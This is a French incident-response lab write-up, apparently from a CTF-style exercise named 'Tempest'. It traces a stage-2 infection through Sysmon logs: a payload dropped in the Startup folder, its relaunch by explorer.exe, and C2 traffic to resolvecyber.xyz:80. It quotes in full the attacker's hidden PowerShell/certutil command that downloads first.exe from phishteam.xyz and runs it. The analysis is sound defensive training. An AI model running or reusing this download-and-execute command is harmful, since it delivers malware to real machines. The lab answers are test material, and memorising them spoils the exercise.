# Tempest — 3. Accès initial : l'exécution du stage 2

Les premières constatations montrent une **exécution de second niveau** (*stage 2*) : le document a exécuté avec succès une **commande encodée en Base64**, dont le décodage révèle la chaîne de commandes exacte. Cette partie suit ce qui se passe ensuite : le payload déposé, sa relance au démarrage, puis la connexion au serveur de l'attaquant.

---

## 1. Guide d'investigation

| Conseil | Pourquoi |
|:--|:--|
| Les programmes lancés au démarrage (*autostart*) ont **`explorer.exe`** comme parent | À l'ouverture de session, c'est `explorer.exe` (le shell Windows) qui lance le contenu du dossier Startup |
| Examiner les **enfants de `explorer.exe`** dans la fenêtre temporelle de l'incident | Le payload persistant y apparaît |
| Vérifier les événements **postérieurs** à l'exécution du document : **Event ID 1** (création de processus) et **Event ID 11** (création de fichier) | Pour suivre le dépôt et l'exécution du payload |

---

## 2. Questions

### Question 1 — Quel est le chemin complet du payload écrit sur le système ?

**Méthode** : la commande décodée dans la partie précédente télécharge `update.zip` et le décompresse dans le **dossier Démarrage** de l'utilisateur.

![Commande décodée mentionnant update.zip](00-Images/base64decode.png)

**Réponse** : `C:\Users\benimaru\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup`

### Question 2 — Quelle commande s'exécute quand l'utilisateur compromis se connecte ?

**Méthode** : le payload se lance à l'ouverture de session, donc avec **`explorer.exe`** pour parent. Filtrer sur l'utilisateur **`benimaru`** et sur le parent **`explorer.exe`**.

![Commande lancée par explorer.exe à la connexion](00-Images/command.png)

**Réponse** :

```powershell
C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -w hidden -noni certutil -urlcache -split -f 'http://phishteam.xyz/02dcf07/first.exe' C:\Users\Public\Downloads\first.exe; C:\Users\Public\Downloads\first.exe
```

| Élément | Rôle |
|:--|:--|
| `powershell.exe -w hidden -noni` | PowerShell **caché** et **non interactif** |
| `certutil -urlcache -split -f '…/first.exe' …` | **Téléchargement** de `first.exe` avec un outil Windows légitime (**LOLBin**) |
| `C:\Users\Public\Downloads\first.exe` | Enregistrement dans un dossier **accessible à tous**, puis **exécution** |

### Question 3 — Quel est le SHA256 du binaire de stage 2 téléchargé ?

**Méthode** : le binaire s'appelle `first.exe` ; son hash apparaît dans **SysmonView**.

![Hash de first.exe dans SysmonView](00-Images/first.png)

**Réponse** : `CE278CA242AA2023A4FE04067B0A32FBD3CA1599746C160949868FFC7FC3D7D8`

### Question 4 — Quels domaine et port le stage 2 utilise-t-il pour son C2 ? (format `domaine:port`)

**Méthode** : sur la capture précédente, `first.exe` émet plusieurs **requêtes DNS** vers un domaine suspect.

**Réponse** : `resolvecyber.xyz:80`

---

> [!TIP]
> **À retenir**
> - Persistance : le payload est déposé dans le **dossier Startup** et relancé par **`explorer.exe`** à chaque connexion.
> - Stage 2 : `certutil` télécharge **`first.exe`** dans `C:\Users\Public\Downloads`, qui contacte son C2 **`resolvecyber.xyz:80`**.
> - Pour retrouver une exécution au démarrage : filtrer sur l'**utilisateur** et le parent **`explorer.exe`**.
